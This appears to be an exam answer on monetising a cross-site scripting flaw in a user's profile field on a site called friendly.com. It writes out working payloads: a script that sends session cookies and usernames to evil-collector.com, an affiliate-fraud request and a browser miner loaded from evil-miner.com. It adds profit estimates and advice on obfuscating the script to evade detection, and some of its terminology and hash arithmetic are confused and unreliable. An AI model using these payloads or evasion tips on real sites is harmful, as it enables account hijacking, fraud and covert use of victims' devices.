# Question B – Monetizing the Vulnerability  

Eve can turn the reflected XSS in her “about‑me” field into a revenue‑generating channel by delivering malicious payloads that either (i) harvest credentials and sell them on the underground market, (ii) redirect victims to affiliate or advertising pages, or (iii) inject hidden cryptocurrency‑mining scripts. Below each approach is described in detail together with the economic incentive for Eve.

---

## 1. Credential Harvesting and Sale  

1. **Payload** – Eve injects a script that reads the currently‑logged‑in user’s username (displayed in the corner of the page) and any authentication cookies that the site stores for that session.  
   ```html
   <script>
     // Read the visible username
     const user = document.querySelector('#username').textContent;

     // Extract the session cookie (same‑site, http‑only flag must be absent)
     const cookie = document.cookie;

     // Send the data to Eve’s server
     fetch('https://evil‑collector.com/steal', {
       method: 'POST',
       mode: 'no-cors',
       body: JSON.stringify({user, cookie})
     });
   </script>
   ```

2. **Monetisation** –  
   * The stolen session identifiers can be sold to other criminals who use them to impersonate the victims on “friendly.com”, e.g., to post spam, phishing links, or to rent the accounts for social‑engineering campaigns.  
   * Alternatively, the usernames (even without cookies) are valuable for targeted phishing: Eve can bundle lists of active usernames and sell them on dark‑web marketplaces for $0.10‑$0.30 per record.  

3. **Economic Reasoning** – If Eve’s profile receives *N* unique visitors per day (even a modest 500) and 1 % of them are valuable targets, she can harvest 5 credential sets per day. At a conservative price of $5 per set, this yields **$25 / day**, i.e. **≈ $750 / month**.

---

## 2. Affiliate‑Link Redirection  

1. **Payload** – The script silently redirects the victim’s browser to a third‑party merchant using an affiliate URL, or opens a new hidden tab that loads the merchant’s landing page.  
   ```html
   <script>
     // Build an affiliate URL that rewards Eve (e.g., Amazon Associate)
     const aff = 'https://www.amazon.com/dp/B00XYZ?tag=eve123-20';
     
     // Redirect the victim (or open in background)
     const img = new Image();               // avoids pop‑up blockers
     img.src = aff;                         // triggers HTTP GET
   </script>
   ```

2. **Monetisation** – Each time a victim loads the affiliate URL, the merchant records a *click* or *impression* that generates a small payout (typically $0.01‑$0.02 per click, higher for actual purchases).  

3. **Economic Reasoning** – With the same 500 daily visitors, a click‑through rate of 2 % yields 10 clicks per day. At $0.015 per click, Eve earns **$0.15 / day** → **≈ $45 / month**.  
   *If a fraction of those clicks convert to sales (average commission $1‑$2), the revenue can easily rise to a few hundred dollars per month.*

---

## 3. Hidden Cryptocurrency Mining (Drive‑By Mining)  

1. **Payload** – Eve injects a lightweight web‑miner (e.g., a Coinhive‑style script) that runs in the background while the victim views her profile.  
   ```html
   <script src="https://evil‑miner.com/miner.js"></script>
   <script>
     const miner = new Miner('evil‑miner.com', 'PUBLIC_KEY');
     miner.start();
   </script>
   ```

2. **Monetisation** – The script consumes CPU cycles of the victim’s device to mine a proof‑of‑work cryptocurrency (e.g., Monero). Revenue is proportional to total hash‑rate * time.  

3. **Economic Reasoning** – Assume each visitor’s browser contributes ~30 H/s for a 5‑second view. With 500 visitors per day:  

   *Total hash‑seconds per day* = 30 H/s × 5 s × 500 ≈ 75 000 H·s = 20.8 MH (mega‑hash).  

   Current Monero block reward and market price (≈ $150 per XMR) translates to roughly **$0.0002 per MH** (order‑of‑magnitude estimate).  

   Daily earnings ≈ $0.004 → **≈ $0.12 / month**.  
   While modest, the cost to the victim is zero and the attack scales automatically; a larger audience or a longer dwell time can increase earnings to a few dollars per month, enough to offset the effort of maintaining the malicious profile.

---

## 4. Combination & Amplification  

Eve can embed **all three** payloads in a single profile, using conditional logic to avoid detection (e.g., run the miner only after a credential‑stealing request succeeds). This hybrid approach maximises per‑visitor revenue:

| Payload | Expected revenue (per 500 visitors) |
|---------|--------------------------------------|
| Credential sale                | $25 / day |
| Affiliate clicks               | $0.15 / day |
| Crypto mining                  | $0.004 / day |
| **Total**                      | **≈ $25.16 / day** ≈ **$750 / month** |

Even if only a fraction of the visitors are unique (some repeat), the per‑day income remains in the same order of magnitude.

---

## 5. Operational Considerations  

* **Stealth** – The script should be obfuscated (base64‑encoded, split into fragments) to evade simple content‑filtering rules.  
* **Persistence** – Eve must keep the malicious HTML in her profile (the site does not sanitize it). Periodic “refresh” of the payload can bypass static signature‑based detection.  
* **Legal risk** – Selling stolen credentials or running a mining script without consent is illegal; the exam asks only for the *technical* monetisation path, not the moral assessment.

---

### Conclusion  

By exploiting the XSS flaw in the “about‑me” field, Eve can monetize the vulnerability in three practical ways: (1) harvesting and selling authentication data, (2) redirecting victims to affiliate URLs, and (3) running hidden cryptocurrency miners. The most lucrative channel is credential harvesting, which can generate **hundreds of dollars per month** even with a modest visitor count, while affiliate redirection and mining provide supplementary income streams. The combination of these techniques turns a purely privacy‑breaking bug into a profitable attack vector.
